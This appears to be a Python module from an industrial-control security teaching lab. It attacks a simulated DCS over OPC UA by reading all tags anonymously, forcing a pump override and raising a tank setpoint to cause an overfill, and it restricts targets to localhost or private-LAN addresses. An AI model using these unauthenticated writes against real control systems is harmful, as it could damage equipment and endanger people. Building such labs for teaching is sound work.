"""Lab attacks on the simulated DCS over OPC UA. Run in a second terminal while --dcs and --admin --opcua run.

    python "FAULT OR ATTACK.py" --opcua-attack browse       read every tag with no login
    python "FAULT OR ATTACK.py" --opcua-attack pump-on      set the pump hand override: the console goes ATTACK
    python "FAULT OR ATTACK.py" --opcua-attack pump-off     release it
    python "FAULT OR ATTACK.py" --opcua-attack overfill     raise the level setpoint to 98 %
    python "FAULT OR ATTACK.py" --opcua-attack reset-fill   put it back
    add  --opcua opc.tcp://192.168.1.50:4840/fault-or-attack/  to attack the control laptop across your own Wi-Fi

Why it works: the simulated DCS runs with no OPC UA security, like many installs in the field. OPC UA itself can
require a login, signing and encryption (and a real DCS should); the weakness is the setup, not the protocol.
Safety: only this laptop or a private-LAN address is accepted, never the internet. Attack only your own lab DCS.
"""

from __future__ import annotations

import asyncio
from urllib.parse import urlsplit

from ..modbus.attacker import allowed_target
from . import default_url, require
from .tags import FILL_TAG, FORCE_TAG, NAMESPACE, PROCESS_TAGS

ACTIONS = ("browse", "pump-on", "pump-off", "overfill", "reset-fill")


def run(action: str, url: str | None = None, level: float = 98.0, say=print) -> None:
    if action not in ACTIONS:
        raise ValueError(f"Unknown OPC UA attack {action!r}. Choose from {list(ACTIONS)}")
    url = url or default_url()
    host = urlsplit(url).hostname or ""
    if not allowed_target(host):
        raise ValueError(f"Refusing to attack {host!r}: only this laptop (127.x.x.x) or a private-LAN address is "
                         "allowed. Attack only your own lab DCS, on a network you own.")
    require()
    asyncio.run(_attack(action, url, level, say))


async def _attack(action: str, url: str, level: float, say) -> None:
    from asyncua import Client, ua
    try:
        client = Client(url, timeout=4)
        await client.connect()
    except Exception as e:
        raise ConnectionError(f"cannot reach the DCS at {url} ({e or type(e).__name__}). "
                              'Start it with: python "FAULT OR ATTACK.py" --dcs') from e
    try:
        try:
            idx = await client.get_namespace_index(NAMESPACE)
        except ValueError:
            raise ConnectionError(f"{url} is an OPC UA server, but not the Fault or Attack lab DCS") from None
        node = lambda tag: client.get_node(f"ns={idx};s={tag}")   # noqa: E731
        say(f"Connected to {url} with no username or password.")
        if action == "browse":
            tags = [t for t, _, _ in PROCESS_TAGS.values()] + [FORCE_TAG, FILL_TAG]
            values = await client.read_attributes([node(t) for t in tags])
            for tag, dv in zip(tags, values):
                shown = dv.Value.Value if dv.StatusCode.is_good() and dv.Value is not None else "(bad quality)"
                if isinstance(shown, float):
                    shown = f"{shown:.1f}"
                say(f"  {tag:<18} {shown}" + ("   <- writable" if tag in (FORCE_TAG, FILL_TAG) else ""))
            say("Every tag read anonymously: the DCS has no OPC UA security turned on.")
        elif action in ("pump-on", "pump-off"):
            on = action == "pump-on"
            await node(FORCE_TAG).write_value(ua.DataValue(ua.Variant(on, ua.VariantType.Boolean)))
            say(f"Wrote {FORCE_TAG} = {on}. " + ("The pump now runs whatever the controller says: the tank keeps "
                                                   "filling. Watch the console." if on else
                                                   "The pump is back under the controller."))
        else:
            target = level if action == "overfill" else 60.0
            await node(FILL_TAG).write_value(ua.DataValue(ua.Variant(float(target), ua.VariantType.Double)))
            say(f"Wrote {FILL_TAG} = {target:.0f} %." + (" The controller obeys and fills the tank nearly to the top."
                                                        if action == "overfill" else ""))
    finally:
        await client.disconnect()
